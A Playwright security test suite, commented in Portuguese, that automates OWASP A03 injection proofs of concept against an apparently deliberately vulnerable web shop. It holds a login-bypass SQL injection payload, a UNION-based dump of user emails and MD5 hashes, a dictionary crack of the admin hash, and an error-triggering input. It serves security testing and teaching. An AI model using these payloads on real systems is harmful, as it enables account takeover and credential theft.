import { test, expect } from '@playwright/test';
import { ADMIN_EMAIL, md5 } from '../utils/api';
import { MD5_REGEX, dumpUsersViaUnion, findRowWith } from '../utils/sqli';

/**
 * OWASP Top 10 2021 — A03: Injection
 *
 * Cada teste é uma prova de conceito automatizada: a asserção confirma que
 * a vulnerabilidade existe. Em um sistema real, a mesma verificação seria
 * invertida e viraria um teste de regressão de segurança.
 */
test.describe('A03 — Injeção', () => {
  test('VULN-001 SQL Injection no login permite entrar como administrador sem senha', async ({ request }) => {
    const res = await request.post('/rest/user/login', {
      data: { email: "' OR 1=1--", password: 'qualquer-coisa' },
    });

    expect(res.status()).toBe(200);
    const { authentication } = await res.json();
    expect(authentication.token).toBeTruthy();
    // A consulta adulterada retorna o primeiro usuário da tabela: o administrador
    expect(authentication.umail).toBe(ADMIN_EMAIL);
  });

  test('VULN-002 SQL Injection (UNION) na busca de produtos expõe e-mails e hashes de senha', async ({ request }) => {
    const { columns, rows } = await dumpUsersViaUnion(request);
    test.info().annotations.push({ type: 'colunas descobertas', description: String(columns) });

    const admin = findRowWith(rows, ADMIN_EMAIL);
    expect(admin, 'linha do administrador vazada pela UNION').toBeDefined();
    const hash = Object.values(admin!).find((v) => typeof v === 'string' && MD5_REGEX.test(v));
    expect(hash, 'hash de senha no formato MD5').toBeDefined();
    expect(rows.length).toBeGreaterThan(5);
  });

  test('VULN-003 senhas armazenadas com MD5 sem salt são quebráveis', async ({ request }) => {
    const { rows } = await dumpUsersViaUnion(request);
    const admin = findRowWith(rows, ADMIN_EMAIL)!;
    const adminHash = Object.values(admin).find((v) => typeof v === 'string' && MD5_REGEX.test(v)) as string;

    // Ataque de dicionário com senhas comuns: MD5 sem salt é instantâneo de quebrar
    const dicionario = ['123456', 'password', 'admin', 'admin123', 'qwerty', 'letmein'];
    const quebrada = dicionario.find((senha) => md5(senha) === adminHash);

    expect(quebrada, 'senha do admin encontrada no dicionário').toBeDefined();
    test.info().annotations.push({ type: 'senha recuperada', description: quebrada! });
  });

  test('VULN-004 erro de banco de dados é exibido ao usuário', async ({ request }) => {
    // Parênteses e aspa sem fechamento quebram a sintaxe da consulta
    const res = await request.get('/rest/products/search', { params: { q: "qwert'))" } });
    const body = await res.text();

    expect(res.status(), body.slice(0, 300)).toBeGreaterThanOrEqual(500);
    // A mensagem revela o banco usado e detalhes da consulta, o que ajuda o atacante
    expect(body).toMatch(/SQLITE_ERROR/);
  });
});
